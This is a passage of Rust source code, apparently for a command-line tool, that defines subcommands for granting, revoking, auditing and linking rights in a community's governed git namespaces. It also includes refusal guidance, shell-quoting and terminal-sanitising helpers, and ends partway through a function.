//! `cnm git …` — the community's git namespaces (`git-ns/*`).
//!
//! Two kinds of command, and the difference is who is authorized:
//!
//! - **Changes** (`namespace bind|unbind`, `grant`, `revoke`, `adopt`,
//!   `link`, `unlink`) are signed `git-ns/*` Trust Tasks, signed with this community profile's
//!   key and authorized by *that DID's git rights* in the VTC's records. A
//!   community administrator's role binds namespaces and nothing more: to
//!   grant, this DID must hold a right that carries the authority.
//! - **Listings** (`view`, and the administrator's `namespace list`, `repos`,
//!   `view --admin`, `break-glass-list`) are signed `git-ns/*` reads too —
//!   `git-ns/view`, `git-ns/namespace/list` and `git-ns/repo/list` — answered
//!   from this DID's standing: the administrator's reads to a community
//!   administrator (every namespace) or a namespace's `git.ns.admin` (theirs),
//!   and to nobody on the strength of a session.
//!
//! Every one reaches the VTC over TSP when it advertises it, else DIDComm,
//! else as a signed document over HTTPS (`--transport` pins one), through the
//! connect helper `cnm backup` shares ([`vtc_target::connect_for_tasks`]).
//!
//! A refusal is reported by its specification code with the fix, where there
//! is one — `git-ns:lastOwner` names the grant that makes the revoke possible.

use clap::{Subcommand, ValueEnum};
use serde_json::{Value, json};
use vta_cli_common::duration::parse_duration_secs;
use vta_cli_common::render::shown;
use vta_cli_common::render::{BOLD, DIM, RESET, bin_name, is_json_output, print_json};
use vtc_client::git_ns::{specs, task_error};
use vtc_client::{HolderKey, VtcClient, VtcError};

use vta_sdk::session::TransportChoice;

use crate::auth;
use crate::vtc::{self as vtc_target, VtcTarget};

type CliResult<T = ()> = Result<T, Box<dyn std::error::Error>>;

/// `cnm git …`
#[derive(Subcommand)]
pub enum GitCommands {
    /// Namespaces: bind this community to a forge owner, end it, list them.
    Namespace {
        #[command(subcommand)]
        command: NamespaceCommands,
    },
    /// List the repositories in the namespaces this DID administers
    /// (`git-ns/repo/list`): a community administrator's, every one.
    Repos {
        /// Only this namespace (its identifier, from `namespace list`).
        #[arg(long)]
        namespace: Option<String>,
    },
    /// Grant a git right, signed as this profile's DID.
    Grant {
        /// Who receives the right.
        #[arg(long)]
        subject: String,
        #[arg(long, value_enum)]
        right: RightArg,
        /// Forge-qualified and lowercase: `github.com/acme` or
        /// `github.com/acme/widgets`.
        #[arg(long)]
        resource: String,
        /// Lapse after this long (`90d`, `12h`). `--expires`, as every lapsing
        /// grant spells it (#2589); `--expires-in` is the older name.
        #[arg(
            long = "expires",
            visible_alias = "expires-in",
            value_name = "DURATION"
        )]
        expires_in: Option<String>,
        /// Why — shown to the resource's owners and admins, never published.
        #[arg(long)]
        reason: Option<String>,
    },
    /// Revoke a recorded git right, signed as this profile's DID.
    Revoke {
        #[arg(long)]
        subject: String,
        #[arg(long, value_enum)]
        right: RightArg,
        #[arg(long)]
        resource: String,
        #[arg(long)]
        reason: Option<String>,
    },
    /// Create a repository in a namespace (needs `git.repo.create`). You own
    /// it only if you hold `git.repo.create` by explicit record; a namespace
    /// admin names another member with `--owner`. Where no bot can create it,
    /// prints the steps.
    Create {
        /// The namespace identifier (`namespace list`).
        #[arg(long)]
        namespace: String,
        /// The repository name, lowercase.
        name: String,
        #[arg(long, value_enum, default_value_t = VisibilityArg::Public)]
        visibility: VisibilityArg,
        /// Shown by the forge; do not put anything here you would not publish.
        #[arg(long)]
        description: Option<String>,
        /// An owner's DID, a current member. Repeat for several. Omitted, you
        /// are the owner.
        #[arg(long = "owner")]
        owners: Vec<String>,
    },
    /// Hand this profile's ownership of a repository to someone else.
    Transfer {
        /// `github.com/acme/widgets`.
        resource: String,
        /// Who receives ownership.
        #[arg(long)]
        to: String,
    },
    /// Archive a repository: the forge makes it read-only and every
    /// commit-signing right on it is revoked. No task reverses it.
    Archive {
        /// `github.com/acme/widgets`.
        resource: String,
    },
    /// Bring an existing repository under governance and name its owners.
    Adopt {
        /// `github.com/acme/widgets`.
        resource: String,
        /// An owner's DID. Repeat for several; at least one.
        #[arg(long = "owner", required = true)]
        owners: Vec<String>,
    },
    /// Answer drift the bridge reported on a repository (`git-ns/drift/resolve`).
    Drift {
        #[command(subcommand)]
        command: DriftCommands,
    },
    /// Restore an admin to a headless namespace — one whose every
    /// `git.ns.admin` left or lapsed. Community administrators only, and only
    /// while the namespace is headless.
    Reseat {
        /// The namespace identifier (`namespace list`).
        namespace: String,
        /// The current member who receives `git.ns.admin`.
        #[arg(long)]
        subject: String,
        /// Why the namespace is headless and why this member. Recorded as the
        /// right's reason and shown to the namespace's repository owners.
        #[arg(long)]
        statement: String,
    },
    /// Break the glass: record for this profile's DID an elevated right it
    /// may already grant but, under separation of duties, not to itself
    /// (`git-ns/right/break-glass/0.3`). Needs a passkey gesture bound to this
    /// one request, takes effect at once, never lapses, and is announced to
    /// every other administrator until one ratifies or revokes it.
    BreakGlass {
        #[arg(long, value_enum)]
        right: RightArg,
        /// `github.com/acme` (git.ns.admin, git.repo.create) or
        /// `github.com/acme/widgets` (git.repo.own).
        #[arg(long)]
        resource: String,
        /// Why nobody else could grant it. Required; shown to every
        /// administrator of the namespace and kept in the audit record.
        #[arg(long)]
        justification: String,
    },
    /// Enrol a step-up passkey from a community administrator's invite
    /// (`auth/passkey/enroll/redeem/start/0.1`, signed as this profile's DID
    /// — the invite redeems only for the member it names). Asks for the claim
    /// code the administrator sent separately, then prints the link where your
    /// browser creates the passkey. It answers only step-ups asked of this DID
    /// (a break-glass, say), always beside this profile's signature, and never
    /// signs anyone in.
    EnrolStepUpPasskey {
        /// The invite link (`…/admin/enrol-step-up#token=…`), or its token.
        invite: String,
    },
    /// Ratify another member's break-glass, turning it into an ordinary grant
    /// (`git-ns/right/ratify/0.3`).
    Ratify {
        /// Who broke the glass.
        #[arg(long)]
        subject: String,
        #[arg(long, value_enum)]
        right: RightArg,
        /// The resource exactly as recorded.
        #[arg(long)]
        resource: String,
        /// The record's `breakGlass.recordedAt`, as `break-glass-list` shows it: binds
        /// the ratification to the break-glass you read.
        #[arg(long)]
        break_glass_at: String,
        /// Why — kept in the audit record and sent to every administrator.
        #[arg(long)]
        statement: Option<String>,
    },
    /// Every break-glass record in the namespaces you administer, unratified
    /// first (`git-ns/view` with `scope: administrator`, `breakGlass: true`).
    BreakGlassList {
        /// Only this namespace or repository (`github.com/acme`).
        #[arg(long)]
        resource: Option<String>,
    },
    /// Have the bridge re-apply the forge roles of every repository in a
    /// namespace, or of one repository, from the VTC's rights under the
    /// bridge's current role map (`git-ns/roles/reproject`). No right changes.
    /// Community administrators and the namespace's admins; a repository's
    /// owner, for that repository.
    Reproject {
        /// `github.com/acme` (every active or orphaned repository in it) or
        /// `github.com/acme/widgets`.
        resource: String,
        /// Why, for the audit record.
        #[arg(long)]
        reason: Option<String>,
    },
    /// What this profile's DID may see (`git-ns/view`), with its linked forge
    /// accounts, or with `--admin` every record and reason in the namespaces
    /// it administers. Break-glass records are flagged, and every unratified
    /// one is listed.
    View {
        #[arg(long)]
        resource: Option<String>,
        #[arg(long)]
        admin: bool,
    },
    /// Link your account on a forge to this profile's DID
    /// (`git-ns/account/link`), so the bridge can give it the forge roles
    /// this DID's rights call for. With `--list`, show the linked accounts.
    ///
    /// One account per forge: linking again replaces the one linked there,
    /// and `git unlink` removes it.
    Link {
        /// The forge host: `github.com`, `codeberg.org`, a GHES or Forgejo
        /// host. It needs a bridge-mode namespace.
        #[arg(long, required_unless_present_any = ["list", "status"])]
        forge: Option<String>,
        /// List the forge accounts linked to this profile's DID.
        #[arg(long, conflicts_with_all = ["forge", "status", "no_wait"])]
        list: bool,
        /// Follow a link begun earlier, by the link id it printed.
        #[arg(long, value_name = "LINK_ID", conflicts_with = "forge")]
        status: Option<String>,
        /// Print where to authorise (or, with `--status`, where the link
        /// stands) and return, rather than waiting for the link to finish.
        #[arg(long)]
        no_wait: bool,
    },
    /// Unlink your account on a forge from this profile's DID
    /// (`git-ns/account/unlink`). The bridge withdraws the forge roles it gave
    /// that account; your git rights, and what you may sign, are unchanged.
    Unlink {
        /// The forge host whose linked account to unlink.
        #[arg(long)]
        forge: String,
        /// Unlink only if this is the account linked there (its forge id, as
        /// `git link --list` shows it). Without it, the account linked now is
        /// read first and named, so a re-link in between is never removed.
        #[arg(long)]
        account_id: Option<String>,
    },
}

#[derive(Subcommand)]
pub enum DriftCommands {
    /// Adopt a forge-side role as a right, or have the bridge revert a
    /// forge-side change. Read the item first with `git view --resource`.
    Resolve {
        /// `github.com/acme/widgets`.
        resource: String,
        #[arg(value_enum)]
        action: DriftAction,
        /// The item's type, as `git view` shows it.
        #[arg(long = "type", value_enum)]
        kind: DriftTypeArg,
        /// For a role item: the forge account's id (not its login).
        #[arg(long)]
        account_id: Option<String>,
        /// For a role item: the account's login, for display.
        #[arg(long)]
        account_login: Option<String>,
        /// The item's `observed` value as you read it. Required to adopt: it
        /// is refused if the forge now shows something else.
        #[arg(long)]
        observed: Option<String>,
        /// For `adopt`: the DID of the member who receives the right — the one
        /// you read as linked to the account (`git view --admin`). Required to
        /// adopt, refused on a revert. The VTC adopts nothing unless the
        /// account is still linked to exactly this member.
        #[arg(long)]
        subject: Option<String>,
        #[arg(long)]
        reason: Option<String>,
    },
}

#[derive(Debug, Clone, Copy, ValueEnum)]
pub enum DriftAction {
    Adopt,
    Revert,
}

#[derive(Debug, Clone, Copy, ValueEnum)]
pub enum DriftTypeArg {
    #[value(name = "roleAdded")]
    RoleAdded,
    #[value(name = "roleRemoved")]
    RoleRemoved,
    #[value(name = "roleChanged")]
    RoleChanged,
    #[value(name = "requiredCheckMissing")]
    RequiredCheckMissing,
    #[value(name = "protectionWeakened")]
    ProtectionWeakened,
    #[value(name = "bootstrapMissing")]
    BootstrapMissing,
}

impl DriftTypeArg {
    fn as_str(self) -> &'static str {
        match self {
            DriftTypeArg::RoleAdded => "roleAdded",
            DriftTypeArg::RoleRemoved => "roleRemoved",
            DriftTypeArg::RoleChanged => "roleChanged",
            DriftTypeArg::RequiredCheckMissing => "requiredCheckMissing",
            DriftTypeArg::ProtectionWeakened => "protectionWeakened",
            DriftTypeArg::BootstrapMissing => "bootstrapMissing",
        }
    }

    fn is_role(self) -> bool {
        matches!(
            self,
            DriftTypeArg::RoleAdded | DriftTypeArg::RoleRemoved | DriftTypeArg::RoleChanged
        )
    }
}

/// The `git-ns/drift/resolve` payload for these arguments. The account's
/// forge is the repository's; `login` is display only and defaults to the id.
#[allow(clippy::too_many_arguments)]
fn drift_payload(
    resource: &str,
    action: DriftAction,
    kind: DriftTypeArg,
    account_id: Option<String>,
    account_login: Option<String>,
    observed: Option<String>,
    subject: Option<String>,
    reason: Option<String>,
) -> CliResult<Value> {
    let resource = resource.to_lowercase();
    let mut drift = json!({ "type": kind.as_str() });
    match (kind.is_role(), account_id) {
        (true, Some(id)) => {
            let forge = resource.split('/').next().unwrap_or_default().to_string();
            let login = account_login.unwrap_or_else(|| id.clone());
            drift["account"] = json!({ "forge": forge, "id": id, "login": login });
        }
        (true, None) => {
            return Err(format!(
                "a `{}` item is selected by its account: pass --account-id",
                kind.as_str()
            )
            .into());
        }
        (false, Some(_)) => {
            return Err(format!("a `{}` item has no account", kind.as_str()).into());
        }
        (false, None) => {}
    }
    let action = match action {
        DriftAction::Adopt => "adopt",
        DriftAction::Revert => "revert",
    };
    if let Some(o) = observed {
        drift["observed"] = json!(o);
    } else if action == "adopt" {
        return Err(
            "adopting records a right derived from the observed role: pass --observed \
                    with the value `git view` showed"
                .into(),
        );
    }
    let mut payload = json!({ "resource": resource, "drift": drift, "action": action });
    match (action, subject) {
        ("adopt", Some(s)) => payload["subject"] = json!(s.trim()),
        ("adopt", None) => {
            return Err(
                "adopting records a right for the member linked to the account: pass --subject \
                 with that member's DID, as `git view --admin` shows it"
                    .into(),
            );
        }
        (_, Some(_)) => {
            return Err(
                "a revert changes no right and has no recipient: leave --subject out".into(),
            );
        }
        (_, None) => {}
    }
    if let Some(r) = reason {
        payload["reason"] = json!(r);
    }
    Ok(payload)
}

#[derive(Subcommand)]
pub enum NamespaceCommands {
    /// Bind the community to one owner on one forge. Everything granted in it
    /// is published to the community's Trust Registry, where anyone can read
    /// who owns and who may commit to each repository.
    Bind {
        /// The forge host: `github.com`, `codeberg.org`, a GHES or Forgejo host.
        #[arg(long)]
        forge: String,
        /// The organisation or account, lowercase.
        #[arg(long)]
        owner: String,
        #[arg(long, value_enum, default_value_t = ModeArg::Manual)]
        mode: ModeArg,
    },
    /// End the community's governance of a namespace: every right in it is
    /// revoked and withdrawn from the registry.
    Unbind {
        /// The namespace identifier (`namespace list`).
        namespace: String,
    },
    /// List the bound and pending namespaces this DID administers
    /// (`git-ns/namespace/list`): a community administrator's, every one.
    List,
}

#[derive(Debug, Clone, Copy, ValueEnum)]
pub enum VisibilityArg {
    Public,
    Private,
}

#[derive(Debug, Clone, Copy, ValueEnum)]
pub enum ModeArg {
    Bridge,
    Manual,
}

#[derive(Debug, Clone, Copy, ValueEnum)]
pub enum RightArg {
    #[value(name = "git.ns.admin")]
    NsAdmin,
    #[value(name = "git.repo.create")]
    RepoCreate,
    #[value(name = "git.repo.own")]
    RepoOwn,
    #[value(name = "git.repo.maintain")]
    RepoMaintain,
    #[value(name = "git.commit.sign")]
    CommitSign,
}

impl RightArg {
    fn as_str(self) -> &'static str {
        match self {
            RightArg::NsAdmin => "git.ns.admin",
            RightArg::RepoCreate => "git.repo.create",
            RightArg::RepoOwn => "git.repo.own",
            RightArg::RepoMaintain => "git.repo.maintain",
            RightArg::CommitSign => "git.commit.sign",
        }
    }
}

/// This profile's key, as the signer of `git-ns/*` documents.
pub(crate) fn signing_key(keyring_key: &str) -> CliResult<(String, HolderKey)> {
    let session = auth::loaded_session(keyring_key).ok_or_else(|| {
        format!(
            "no stored identity for this community profile. Run `{} setup` first.",
            bin_name()
        )
    })?;
    let key = auth::store()
        .holder_key(keyring_key)
        .ok_or("no stored identity for this community profile")?
        .map_err(|e| format!("this profile's key cannot sign: {e}"))?;
    Ok((session.client_did, key))
}

/// The fix for a refusal, where the operator's intent maps onto another
/// command.
/// A DID argument, checked as DID-core has it before anything is signed:
/// what the VTC would refuse, and what could not be pasted safely, is caught
/// here with the reason.
pub(crate) fn did_arg(label: &str, value: &str) -> CliResult<String> {
    vta_sdk::identifier::validate_did_core(label, value)?;
    Ok(value.to_string())
}

/// `s` as one shell word that sh, bash, zsh and fish all read back as `s`:
/// unchanged when it holds nothing a shell interprets and does not start with
/// `-` (an option), `=` (zsh's `=cmd` expansion) or `%` (fish's `%self`);
/// otherwise quoted. Every value this module puts into a command it prints
/// goes through here, so a printed command can be pasted as it stands.
///
/// POSIX's `'…'\''…'` is not enough: fish reads `\'` and `\\` as escapes
/// even inside single quotes. So runs without `'` or `\` are single-quoted
/// (nothing else is special there in any of these shells), and each `'` is
/// written `"'"` and each `\` `"\\"`, which mean the same one character in
/// double quotes in POSIX shells and in fish.
fn shell_word(s: &str) -> String {
    let plain = !s.is_empty()
        && !s.starts_with(['-', '=', '%'])
        && s.bytes().all(|b| {
            b.is_ascii_alphanumeric()
                || matches!(
                    b,
                    b'.' | b'_' | b'-' | b'/' | b':' | b'@' | b'%' | b'+' | b'=' | b','
                )
        });
    if plain {
        return s.to_string();
    }
    if s.is_empty() {
        return "''".to_string();
    }
    let mut out = String::with_capacity(s.len() + 2);
    let mut run = String::new();
    let flush = |run: &mut String, out: &mut String| {
        if !run.is_empty() {
            out.push('\'');
            out.push_str(run);
            out.push('\'');
            run.clear();
        }
    };
    for c in s.chars() {
        match c {
            '\'' => {
                flush(&mut run, &mut out);
                out.push_str("\"'\"");
            }
            '\\' => {
                flush(&mut run, &mut out);
                out.push_str("\"\\\\\"");
            }
            c => run.push(c),
        }
    }
    flush(&mut run, &mut out);
    out
}

/// Text from elsewhere (the VTC's refusal message, a DID, what a bridge
/// returned) made safe to print to a terminal: control characters, escapes
/// included, and format characters are shown as `?`.
///
/// Format characters (Unicode category Cf) print as nothing, yet the bidi
/// ones among them — U+202A–202E, U+2066–2069 — reorder what follows, and
/// the zero-width ones hide in plain sight, so a hostile value could make an
/// authorisation URL read as another. Nothing here needs one.
pub(crate) fn terminal_safe(s: &str) -> String {
    s.chars()
        .map(|c| {
            if vta_sdk::untrusted_text::is_unsafe_display_char(c) {
                '?'
            } else {
                c
            }
        })
        .collect()
}

fn guidance(code: &str, message: &str, did: &str) -> String {
    let bin = shell_word(bin_name());
    let (code, message, did) = (
        terminal_safe(code),
        terminal_safe(message),
        terminal_safe(did),
    );
    let hint = match code.as_str() {
        "git-ns:lastOwner" => format!(
            "\nA repository always keeps an owner. Name another first:\n  {bin} git grant \
             --subject <did> --right git.repo.own --resource <repository>\nthen revoke this one."
        ),
        "git-ns/view:notAdministrator"
        | "git-ns/namespace/list:notAdministrator"
        | "git-ns/repo/list:notAdministrator" => format!(
            "\nThe administrator's listings answer a community administrator (every \
             namespace) or a namespace's admin (git.ns.admin, that namespace). {did} is \
             neither for what you asked. Your own rights are in:\n  {bin} git view"
        ),
        "git-ns:lastAdmin" => format!(
            "\nA namespace always keeps an admin. Grant another first:\n  {bin} git grant \
             --subject <did> --right git.ns.admin --resource <namespace>"
        ),
        "permissionDenied" if message.contains("for members of this community") => {
            format!("\nOnly a current member links a forge account, and {did} is not one here.")
        }
        "permissionDenied" if message.contains("elevated_requires_admin") => format!(
            "\nUnder the default `[git_ns] elevated_requires_admin`, an owner cannot transfer, \
             resign ownership, archive or name a co-owner without a community administrator: \
             this VTC has no step-up it can ask a member for yet. Ask a community \
             administrator to run it, e.g.:\n  {bin} git grant --subject <did> --right \
             git.repo.own --resource <repository>"
        ),
        "git-ns:escalation" | "permissionDenied" => format!(
            "\nThese commands are authorized by {did}'s own git rights, not by an admin \
             session. See what it holds:\n  {bin} git view"
        ),
        "git-ns:namespaceNotBound" => "\nThe namespace's binding has not completed: finish \
             the step at the URL `namespace bind` printed, then retry."
            .to_string(),
        "git-ns/namespace/bind:alreadyBound" => {
            format!("\nIt is already bound, or binding. See:\n  {bin} git namespace list")
        }
        "git-ns/namespace/bind:noBridge" => "\nNo bridge serves that forge. Bind with \
             `--mode manual`, or configure `[git_ns.bridges]` on the VTC."
            .to_string(),
        "git-ns:unknownRepo" => format!(
            "\nThe VTC records no repository there. Bring it under governance first:\n  {bin} \
             git adopt <resource> --owner <did>"
        ),
        "git-ns/repo/transfer:notOwner" => format!(
            "\nA transfer hands over your own ownership record. A namespace admin names an \
             owner instead:\n  {bin} git grant --subject <did> --right git.repo.own --resource \
             <repository>"
        ),
        "git-ns/repo/create:nameTaken" => format!(
            "\nThe community already records a repository there. See it:\n  {bin} git view \
             --resource <resource>"
        ),
        "git-ns/right/revoke:notGranted" => "\nNothing to revoke: no live record matches. \
             Implied rights (an owner's commit right, an admin's ownership) are not records."
            .to_string(),
        "git-ns/drift/resolve:subjectChanged" => format!(
            "{message}. The account was linked to someone else after you read it: run `cnm git \
             view --admin --resource …` again and decide about the member it names now."
        ),
        "git-ns/drift/resolve:driftNotFound" => format!(
            "\nNo outstanding item matches — resolved already, or the forge changed since you \
             read it. Read it again:\n  {bin} git view --resource <repository>"
        ),
        // A forge-side lowering is accepted by revoking, not adopting.
        "git-ns/drift/resolve:notAdoptable" if message.contains("no higher") => format!(
            "\nThe forge shows a lower role than the member holds. To accept the lowering, \
             revoke the right:\n  {bin} git revoke --subject <did> --right <right> --resource \
             <repository>\nor revert the item to restore the projected role."
        ),
        "git-ns/drift/resolve:notAdoptable"
        | "git-ns/drift/resolve:accountNotLinked"
        | "git-ns/drift/resolve:noMatchingRight" => format!(
            "\nThis item records no right. Revert it instead:\n  {bin} git drift resolve \
             <repository> revert --type <type> [--account-id <id>]"
        ),
        "git-ns:roleMapUnknown" => format!(
            "\nThe bridge serving this namespace has not reported its role map, so the VTC \
             cannot tell which right this forge role stands for, and assumes no default. It \
             reports when it starts serving the namespace and whenever it reconnects; a bridge \
             older than git-ns/bridge/event 0.3 never does. Adopt once it has reported, or \
             revert the role:\n  {bin} git drift resolve <repository> revert --type <type> \
             [--account-id <id>]"
        ),
        "git-ns/drift/resolve:notRevertible" if message.contains("manual mode") => {
            "\nThe namespace is governed in manual mode: no bridge can change the forge. Undo \
             the change on the forge yourself."
                .to_string()
        }
        "git-ns/drift/resolve:notRevertible" if message.contains("projection") => format!(
            "\nThe account is a member's, and the projection gives it a role here: reverting \
             would not remove it. Adopt the forge-side role, or revoke the member's right:\n  \
             {bin} git revoke --subject <did> --right <right> --resource <repository>"
        ),
        "git-ns/drift/resolve:notRevertible" => "\nThe bridge cannot undo this change: it \
             refused the job, or does not take git-ns/bridge/job 0.6, the version this VTC \
             sends. Remove it on the forge, or upgrade the bridge."
            .to_string(),
        "git-ns/account/link:unsupportedForge" => format!(
            "\nA link is completed by a bridge, so it needs a bridge-mode namespace on that \
             forge; a manual-mode namespace gives nobody a forge role. A community \
             administrator can see what is bound:\n  {bin} git namespace list"
        ),
        "git-ns/account/unlink:notLinked" => {
            format!("\nSee what is linked to {did}:\n  {bin} git link --list")
        }
        "git-ns/account/link-status:unknownLink" => format!(
            "\nA link is answered only to the member who began it, and forgotten some days \
             after it finishes. Start again:\n  {bin} git link --forge <forge>"
        ),
        "git-ns:selfGrantNotAllowed" => "\nThis would give you an elevated right (own, \
             repo.create or ns.admin) on your own authority. Ask another community \
             administrator to do it, or use break-glass (`cnm git break-glass`), which is \
             audited and must be ratified. (A community set up in single-administrator mode \
             waives this with your passkey gesture.)"
            .to_string(),
        "git-ns/right/break-glass:disabled" => "\nThis community's policy has turned \
             break-glass off: another administrator must grant the right."
            .to_string(),
        "git-ns/right/break-glass:notHeadless" => format!(
            "\nThe namespace still has an admin; ask them to grant it:\n  {bin} git grant \
             --subject {did} --right git.ns.admin --resource <namespace>"
        ),
        "git-ns/right/ratify:recordChanged" => format!(
            "\nThe break-glass on record is not the one you read. Read it again:\n  {bin} git \
             break-glass-list"
        ),
        "git-ns/right/ratify:selfRatification" => "\nA break-glass is ratified by another \
             administrator, or not at all."
            .to_string(),
        "git-ns/right/ratify:notBreakGlass" => format!(
            "\nNothing to ratify: no unratified break-glass record matches. See:\n  {bin} git \
             break-glass-list"
        ),
        "git-ns/roles/reproject:manualMode" => "\nThe namespace is governed in manual mode: \
             no bridge projects its roles, so set them on the forge yourself."
            .to_string(),
        "git-ns/roles/reproject:noForgeAccess" => "\nThe bridge lost its access to the \
             forge owner. Once an owner reinstalls the app (or restores the bot), run this again."
            .to_string(),
        "git-ns/namespace/reseat:notHeadless" => format!(
            "\nThe namespace still has an admin; its admins grant git.ns.admin:\n  {bin} git \
             grant --subject <did> --right git.ns.admin --resource <namespace>"
        ),
        _ => String::new(),
    };
    format!("the community refused it ({code}): {message}{hint}")
}

fn explain(err: VtcError, did: &str) -> Box<dyn std::error::Error> {
    // A parked operation stays the typed error it is, so a caller can tell it
    // from a failure with `is_parked` rather than by its text.
    if matches!(err, VtcError::Parked { .. }) {
        return Box::new(err);
    }
    match task_error(&err) {
        Some((code, message)) => guidance(&code, &message, did).into(),
        None => err.to_string().into(),
    }
}

/// Whether `err` is a [`VtcError::Parked`]: the community parked the operation
/// for other administrators' approval (VTI-APV-017), which is not a failure.
///
/// Read off the type, never the text: an error message can carry whatever a
/// refusal or a proxy put in it, and text that merely reads like a parked
/// operation must not turn a failure into a success.
pub(crate) fn is_parked(err: &(dyn std::error::Error + 'static)) -> bool {
    matches!(
        err.downcast_ref::<VtcError>(),
        Some(VtcError::Parked { .. })
    )
}

fn show<T: serde::Serialize>(value: &T) -> CliResult {
    Ok(print_json(value)?)
}

/// What binding a namespace makes public.
fn bind_notice(forge: &str, owner: &str) -> String {
    format!(
        "Rights granted in {forge}/{owner} will be published to the community's Trust \
         Registry: anyone can read who owns and who may commit to each repository."
    )
}

/// Write `notice`, and only then send. The specification requires the public
/// consequence of a bind be stated before the namespace is bound
/// (`git-ns/namespace/bind`, *Request*), and a manual-mode bind is bound by the
/// very request — so the notice cannot follow the response.
async fn announce_then<T>(
    out: &mut impl std::io::Write,
    notice: &str,
    send: impl std::future::Future<Output = T>,
) -> T {
    let _ = writeln!(out, "{DIM}{notice}{RESET}");
    send.await
}

/// How often `git link` asks where a link stands. `git-ns/account/link-status`:
/// a client SHOULD poll no faster than every five seconds.
const LINK_POLL: std::time::Duration = std::time::Duration::from_secs(5);

/// How long past its `expiresAt` a pending link is still polled: the VTC
/// marks it expired on the first poll after that, so this only bounds a VTC
/// that never answers with a final state.
const LINK_GRACE: std::time::Duration = std::time::Duration::from_secs(30);

/// A string member of a response, safe to print.
fn field(v: &Value, pointer: &str) -> String {
    terminal_safe(
        v.pointer(pointer)
            .and_then(Value::as_str)
            .unwrap_or_default(),
    )
}

/// The `url` of a `git-ns/account/link` response, parsed and held to what
/// the specification allows (`^https://`) before anything is printed. What
/// is printed is the parsed form: its host is IDNA-encoded and its path and
/// query percent-encoded, so no character in it can disguise it.
fn authorisation_url(v: &Value) -> Result<url::Url, String> {
    let raw = v.get("url").and_then(Value::as_str).unwrap_or_default();
    let refused = |why: &str| {
        format!(
            "the community returned an authorisation URL this client will not show ({why}): {}",
            terminal_safe(raw)
        )
    };
    let url = url::Url::parse(raw).map_err(|e| refused(&e.to_string()))?;
    if url.scheme() != "https" {
        return Err(refused("not https"));
    }
    if url.host_str().is_none_or(str::is_empty) {
        return Err(refused("no host"));
    }
    if !url.username().is_empty() || url.password().is_some() {
        return Err(refused("it carries credentials"));
    }
    Ok(url)
}

/// What the member does next, from a `git-ns/account/link` response. The
/// device code is shown to the member and nowhere else (the specification's
/// *Data carried*): it is never logged.
fn link_instructions(forge: &str, v: &Value) -> Result<String, String> {
    let url = authorisation_url(v)?;
    let bin = shell_word(bin_name());
    let link_id = v.get("linkId").and_then(Value::as_str).unwrap_or_default();
    let mut out = format!(
        "Authorise the link on {}:\n  {}\n",
        terminal_safe(forge),
        terminal_safe(url.as_str())
    );
    if v.get("userCode").and_then(Value::as_str).is_some() {
        out.push_str(&format!(
            "and enter the code {BOLD}{}{RESET}\n",
            field(v, "/userCode")
        ));
    }
    out.push_str(&format!(
        "{DIM}The link lapses at {}. Follow it later with:\n  {bin} git link --status {}{RESET}",
        field(v, "/expiresAt"),
        shell_word(&terminal_safe(link_id))
    ));
    Ok(out)
}

/// How a link ended, as far as this command saw it.
#[derive(Debug, PartialEq, Eq)]
enum LinkEnd {
    /// Linked: the line to print.
    Linked(String),
    /// Not linked, and no longer worth waiting for (expired, failed, a state
    /// this client does not know), or still pending when this command
    /// stopped waiting: why, for the error.
    NotLinked(String),
}

/// A `git-ns/account/link-status` answer as a [`LinkEnd`]. A `pending`
/// answer is only ever the last one when waiting stopped (`--no-wait`, or
/// the deadline passed), so it is not a success.
fn link_end(v: &Value, did: &str, link_id: &str) -> LinkEnd {
    let bin = shell_word(bin_name());
    let did = terminal_safe(did);
    match v.get("state").and_then(Value::as_str) {
        Some("linked") => LinkEnd::Linked(format!(
            "Linked {} account {BOLD}{}{RESET} (id {}) to {did}.",
            field(v, "/account/forge"),
            field(v, "/account/login"),
            field(v, "/account/id"),
        )),
        Some("pending") => LinkEnd::NotLinked(format!(
            "the link is still pending: it has not been authorised on the forge yet. Follow \
             it with:\n  {bin} git link --status {}",
            shell_word(&terminal_safe(link_id))
        )),
        Some("expired") => LinkEnd::NotLinked(format!(
            "the link lapsed before it was authorised. Start again:\n  {bin} git link --forge \
             <forge>"
        )),
        Some("failed") => LinkEnd::NotLinked(format!(
            "the link failed: the forge refused it (the authorisation was declined, or the \
             bridge could not complete it), or the account is already linked to another \
             member. See what is linked to {did}:\n  {bin} git link --list\nand start again \
             with:\n  {bin} git link --forge <forge>"
        )),
        other => LinkEnd::NotLinked(format!(
            "the community answered a link state this client does not know: {}",
            terminal_safe(other.unwrap_or("(none)"))
        )),
    }
}

/// Report the last link-status answer: as JSON on `out` in JSON mode, as a
/// line otherwise. Either way, anything but `linked` is an error, so the
/// exit status says the same thing in both modes.
fn finish_link(
    out: &mut impl std::io::Write,
    json_mode: bool,
    v: &Value,
    did: &str,
    link_id: &str,
) -> CliResult {
    let end = link_end(v, did, link_id);
    if json_mode {
        let text = serde_json::to_string_pretty(v)?;
        writeln!(out, "{}", vta_cli_common::render::json_for_terminal(&text))?;
    }
    match end {
        LinkEnd::Linked(line) => {
            if !json_mode {
                writeln!(out, "{}", vta_cli_common::render::terminal_text(&line))?;
            }
            Ok(())
        }
        LinkEnd::NotLinked(why) => Err(why.into()),
    }
}

/// `git-ns/view/0.7`'s `accounts`, one line each.
fn account_lines(accounts: &Value) -> Vec<String> {
    accounts
        .as_array()
        .into_iter()
        .flatten()
        .map(|a| {
            format!(
                "{BOLD}{}{RESET}  {}  id {}  {DIM}linked {}{RESET}",
                field(a, "/account/forge"),
                field(a, "/account/login"),
                field(a, "/account/id"),
                field(a, "/linkedAt"),
            )
        })
        .collect()
}

/// The forge id of the account linked on `forge`, from `git-ns/view/0.7`'s
/// `accounts`.
fn linked_account_id(accounts: &Value, forge: &str) -> Option<String> {
    accounts
        .as_array()?
        .iter()
        .find(|a| a.pointer("/account/forge").and_then(Value::as_str) == Some(forge))?
        .pointer("/account/id")
        .and_then(Value::as_str)
        .map(str::to_string)
}

/// A `git-ns/account/unlink` response, as the line to print.
fn unlink_line(v: &Value, did: &str) -> String {
    format!(
        "Unlinked {} account {BOLD}{}{RESET} (id {}) from {}. The bridge withdraws the forge \
         roles it gave that account; your git rights are unchanged.",
        field(v, "/unlinked/forge"),
        field(v, "/unlinked/login"),
        field(v, "/unlinked/id"),
        terminal_safe(did),
    )
}

/// Ask `poll` until it answers a state other than `pending`, or `deadline`
/// plus [`LINK_GRACE`] has passed by `now`, sleeping with `sleep` between
/// asks. Returns the last answer. Without a deadline it asks until a final
/// state: the VTC marks a lapsed link expired on the next ask.
async fn follow<P, PF, S, SF>(
